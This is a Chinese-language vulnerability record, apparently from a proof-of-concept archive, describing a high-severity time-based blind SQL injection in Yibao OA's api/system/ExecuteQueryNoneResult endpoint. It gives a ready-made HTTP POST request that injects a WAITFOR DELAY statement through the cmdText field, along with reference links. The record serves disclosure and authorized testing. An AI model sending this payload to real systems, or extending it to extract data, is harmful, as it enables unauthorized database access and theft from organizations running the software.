---
title: 易宝OA api/system/ExecuteQueryNoneResult SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,盲注
vendor: 易宝
product: 易宝OA
published: '2025-12-05'
poc: Public
language: http
source: https://gobysec.net/updates#Yibao
biupoc_url: https://poc.biu.life/ti/BZtZLiY41wfvd3M6kne3RwiHY-VwdZdoahHj38xpqpgB8m2dkyJmx_OCsBlUSdjvdeYVXEeX07LImk2s9L6uFATe6WFIjx4j6AqBIrAjJFQdtTFtPdU
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E6%98%93%E5%AE%9DOA/%E6%98%93%E5%AE%9DOA-ExecuteQueryNoneResult%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1828684862620200962
- https://www.ddpoc.com/DVB-2024-6549.html
- https://cn-sec.com/archives/3289135.html
- https://www.wlaqsys.com/archives/12899
- https://github.com/Nriver/wy876-POC
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://wiki.shikangsi.com/post/5342/
---

# 易宝OA api/system/ExecuteQueryNoneResult SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BZtZLiY41wfvd3M6kne3RwiHY-VwdZdoahHj38xpqpgB8m2dkyJmx_OCsBlUSdjvdeYVXEeX07LImk2s9L6uFATe6WFIjx4j6AqBIrAjJFQdtTFtPdU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,盲注
- **影响产品**：易宝OA
- **收录日期**：2025-12-05
- **PoC 状态**：Public

## 描述

易宝OA是一款广泛应用于企业管理的办公自动化系统，提供高效的工作流管理和数据处理功能。在 api/system/ExecuteQueryNoneResult 接口中存在SQL时间注入漏洞，攻击者可以通过构造恶意的SQL语句，未经授权地访问或操作数据库中的敏感数据，可能导致数据泄露或篡改。

## PoC

```http
POST /api/system/ExecuteQueryNoneResult HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

token=zxh&cmdText=;WAITFOR DELAY '0:0:0'--
```

独立文件：[`pocs/2025/2025_易宝oa-api-system-executequerynoneresult-sql-注入漏洞.http`](../../pocs/2025/2025_易宝oa-api-system-executequerynoneresult-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Yibao
- https://github.com/adysec/POC/blob/main/wpoc/%E6%98%93%E5%AE%9DOA/%E6%98%93%E5%AE%9DOA-ExecuteQueryNoneResult%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1828684862620200962
- https://www.ddpoc.com/DVB-2024-6549.html
- https://cn-sec.com/archives/3289135.html
- https://www.wlaqsys.com/archives/12899
- https://github.com/Nriver/wy876-POC
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://wiki.shikangsi.com/post/5342/
